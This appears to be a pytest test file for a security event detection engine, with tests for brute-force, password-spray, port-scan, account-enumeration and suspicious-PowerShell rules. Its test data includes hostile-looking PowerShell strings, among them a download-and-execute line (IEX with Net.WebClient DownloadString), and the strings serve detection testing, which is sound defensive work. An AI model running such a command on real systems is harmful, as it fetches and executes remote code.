
from types import SimpleNamespace

import pytest

from backend.detection import engine


@pytest.fixture(autouse=True)
def reset_detection_state():
    engine._failed_logins.clear()
    engine._password_spray_attempts.clear()
    engine._login_correlation.clear()
    engine._port_activity.clear()
    engine._account_enumeration_activity.clear()
    engine._account_enumeration_last_alert.clear()


def make_event(**kwargs):
    defaults = {
        "event_type": "unknown",
        "outcome": "observed",
        "source_ip": "192.0.2.10",
        "username": "testuser",
        "message": "Test event",
        "destination_port": None,
        "destination_ip": None,
    }
    defaults.update(kwargs)
    return SimpleNamespace(**defaults)


def test_brute_force_detection():
    result = None

    for _ in range(5):
        event = make_event(
            event_type="login",
            outcome="failed",
        )
        result = engine.analyze_event(event)

    assert result["detected"] is True
    assert result["rule_id"] == "BRUTE_FORCE"

def test_different_users_same_ip_not_brute_force():
    result = None

    for i in range(5):
        event = make_event(
            event_type="login",
            outcome="failed",
            username=f"user{i}",
        )
        result = engine.analyze_event(event)

    assert result["detected"] is True
    assert result["rule_id"] == "PASSWORD_SPRAY"

def test_password_spray_detection():
    result = None

    for i in range(5):
        event = make_event(
            event_type="login",
            outcome="failed",
            username=f"user{i}",
        )
        result = engine.analyze_event(event)

    assert result["detected"] is True
    assert result["rule_id"] == "PASSWORD_SPRAY"


def test_suspicious_powershell_detection():
    event = make_event(
        event_type="powershell_script",
        message="powershell.exe -EncodedCommand TEST",
    )

    result = engine.analyze_event(event)

    assert result["detected"] is True
    assert result["rule_id"] == "SUSPICIOUS_POWERSHELL"


def test_suspicious_process_detection():
    event = make_event(
        event_type="process_creation",
        message="powershell.exe -EncodedCommand TEST",
    )

    result = engine.analyze_event(event)

    assert result["detected"] is True
    assert result["rule_id"] == "SUSPICIOUS_PROCESS"


def test_privilege_assignment_is_audit_only():
    event = make_event(
        event_type="privilege_assignment",
        message="Special privileges assigned. Actor: SYSTEM.",
    )

    result = engine.analyze_event(event)

    assert result["detected"] is False
    assert result["severity"] == "low"


def test_normal_service_installation_is_audit_only():
    event = make_event(
        event_type="service_install",
        message=(
            r'New Windows service installation. '
            r'Image path: C:\Program Files\McAfee\service.exe'
        ),
    )

    result = engine.analyze_event(event)

    assert result["detected"] is False
    assert result["severity"] == "low"


def test_suspicious_service_installation():
    event = make_event(
        event_type="service_install",
        message=r'Image path: C:\Users\Public\payload.exe',
    )

    result = engine.analyze_event(event)

    assert result["detected"] is True
    assert result["rule_id"] == "SUSPICIOUS_SERVICE_INSTALL"


def test_explicit_port_scan_detection():
    event = make_event(event_type="port_scan")

    result = engine.analyze_event(event)

    assert result["detected"] is True
    assert result["rule_id"] == "PORT_SCAN"

def test_multiple_ports_same_destination_detected():
    result = None

    for port in range(20, 28):
        event = make_event(
            event_type="network_connection",
            source_ip="192.0.2.10",
            destination_ip="198.51.100.20",
            destination_port=port,
        )
        result = engine.analyze_event(event)

    assert result["detected"] is True
    assert result["rule_id"] == "PORT_SCAN"


def test_ports_to_different_destinations_not_combined():
    result = None

    for port in range(20, 24):
        event = make_event(
            event_type="network_connection",
            source_ip="192.0.2.10",
            destination_ip="198.51.100.20",
            destination_port=port,
        )
        result = engine.analyze_event(event)

    for port in range(30, 34):
        event = make_event(
            event_type="network_connection",
            source_ip="192.0.2.10",
            destination_ip="198.51.100.30",
            destination_port=port,
        )
        result = engine.analyze_event(event)

    assert result["detected"] is False    

def test_detection_state_cleanup():
    from datetime import datetime, timezone, timedelta

    old_time = datetime.now(timezone.utc) - timedelta(minutes=10)

    engine._failed_logins[("192.0.2.10", "testuser")].append(old_time)
    engine._password_spray_attempts["192.0.2.10"].append(
        (old_time, "testuser")
    )
    engine._login_correlation[("192.0.2.10", "testuser")].append(
        old_time
    )
    engine._port_activity[("192.0.2.10", "198.51.100.20")].append(
        (old_time, 443)
    )

    engine.cleanup_detection_state()

    assert len(engine._failed_logins) == 0
    assert len(engine._password_spray_attempts) == 0
    assert len(engine._login_correlation) == 0
    assert len(engine._port_activity) == 0

def test_malware_detection():
    event = make_event(
        event_type="malware_detected",
        message="Synthetic malware test",
    )

    result = engine.analyze_event(event)

    assert result["detected"] is True
    assert result["severity"] == "critical"
    assert result["rule_id"] == "MALWARE"



def test_normal_conhost_process_is_audit_only():
    event = make_event(
        event_type="process_creation",
        message=(
            r"Process: C:\Windows\System32\conhost.exe. "
            r"Command line: \??\C:\Windows\system32\conhost.exe "
            r"0xffffffff -ForceV1."
        ),
    )

    result = engine.analyze_event(event)

    assert result["detected"] is False
    assert result["severity"] == "low"

def test_unusual_conhost_command_line_is_not_auto_suppressed():
    event = make_event(
        event_type="process_creation",
        message=(
            r"Process: C:\Windows\System32\conhost.exe. "
            r"Command line: conhost.exe unusual_argument."
        ),
    )

    result = engine.analyze_event(event)

    assert result["detected"] is False
    assert result["severity"] == "low"
    assert result["rule_id"] is None

def test_mcafee_component_process_is_audit_only():
    event = make_event(
        event_type="process_creation",
        message=(
            r"Process: C:\Program Files\McAfee\wps\1.39.160.1"
            r"\sustainability\mc-sustainability.exe. "
            r"Command line: mc-sustainability.exe."
        ),
    )

    result = engine.analyze_event(event)

    assert result["detected"] is False
    assert result["severity"] == "low"


def test_suspicious_powershell_is_not_suppressed():
    event = make_event(
        event_type="process_creation",
        message=(
            r"Process: C:\Windows\System32\WindowsPowerShell\v1.0"
            r"\powershell.exe. "
            r"Command line: powershell.exe -EncodedCommand TEST"
        ),
    )

    result = engine.analyze_event(event)

    assert result["detected"] is True
    assert result["rule_id"] == "SUSPICIOUS_PROCESS"


def make_account_audit_event(username, pid="0x3588",
                              process=r"C:\Windows\System32\svchost.exe"):
    return make_event(
        event_type="account_audit",
        username=username,
        message=(
            f"Account group membership enumerated. "
            f"Target: {username}. "
            f"Caller Process: {process}. "
            f"Caller PID: {pid}. "
        ),
    )


def test_account_enumeration_below_threshold():
    for i in range(5):
        result = engine.analyze_event(
            make_account_audit_event(f"user{i}")
        )

    assert result["detected"] is False
    assert "5/6" in result["reason"]


def test_account_enumeration_six_unique_accounts_detected():
    result = None

    for i in range(6):
        result = engine.analyze_event(
            make_account_audit_event(f"user{i}")
        )

    assert result["detected"] is True
    assert result["severity"] == "medium"
    assert result["rule_id"] == "ACCOUNT_ENUMERATION_BURST"


def test_account_enumeration_duplicate_alert_suppressed():
    result = None

    for i in range(6):
        result = engine.analyze_event(
            make_account_audit_event(f"user{i}")
        )

    assert result["detected"] is True

    result = engine.analyze_event(
        make_account_audit_event("another_user")
    )

    assert result["detected"] is False


def test_account_enumeration_different_pid_separate_tracking():
    for i in range(5):
        engine.analyze_event(
            make_account_audit_event(f"user{i}", pid="0x3588")
        )

    result = engine.analyze_event(
        make_account_audit_event("user5", pid="0x4000")
    )

    assert result["detected"] is False


def test_account_enumeration_expired_events_excluded():
    from datetime import datetime, timezone, timedelta

    key = (r"c:\windows\system32\svchost.exe", "0x3588")
    old_time = datetime.now(timezone.utc) - timedelta(seconds=61)

    engine._account_enumeration_activity[key].append(
        (old_time, "old_user1")
    )
    engine._account_enumeration_activity[key].append(
        (old_time, "old_user2")
    )

    result = engine.analyze_event(
        make_account_audit_event("new_user")
    )

    assert result["detected"] is False
    assert "1/6" in result["reason"]


def test_account_enumeration_missing_caller_details():
    event = make_event(
        event_type="account_audit",
        username="testuser",
        message="Account group membership enumerated.",
    )

    result = engine.analyze_event(event)

    assert result["detected"] is False
    assert result["severity"] == "low"


def test_normal_powershell_commands_are_audit_only():
    messages = [
        "powershell.exe Get-Content README.md",
        "powershell.exe Select-String -Pattern 'test' README.md",
    ]

    for message in messages:
        result = engine.analyze_event(
            make_event(
                event_type="powershell_script",
                message=message,
            )
        )

        assert result["detected"] is False
        assert result["severity"] == "low"


@pytest.mark.parametrize(
    "message",
    [
        "powershell.exe -EncodedCommand TEST",
        "powershell.exe -WindowStyle Hidden",
        "powershell.exe IEX (New-Object Net.WebClient).DownloadString('https://example.com')",
    ],
)
def test_suspicious_powershell_variants_are_detected(message):
    result = engine.analyze_event(
        make_event(
            event_type="powershell_script",
            message=message,
        )
    )

    assert result["detected"] is True
    assert result["rule_id"] == "SUSPICIOUS_POWERSHELL"
